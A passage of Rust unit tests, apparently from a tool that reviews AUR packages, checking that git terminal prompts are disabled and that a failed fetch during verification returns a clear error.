            assert!(env.contains(&("GIT_TERMINAL_PROMPT".into(), "0".into())));
        }
    }

    #[test]
    fn verify_fetch_failure_is_an_error() {
        let fx = Fx::new();
        fx.push("bar", &[("PKGBUILD", b"x\n")], "1");
        let r = fx.review("bar");
        std::fs::remove_dir_all(fx.origin("bar")).unwrap();
        let e = fx.verify(&[("bar", &r.commit)]).unwrap_err();
        assert!(e.starts_with("Couldn't check bar on the AUR: "), "{e}");
    }
}
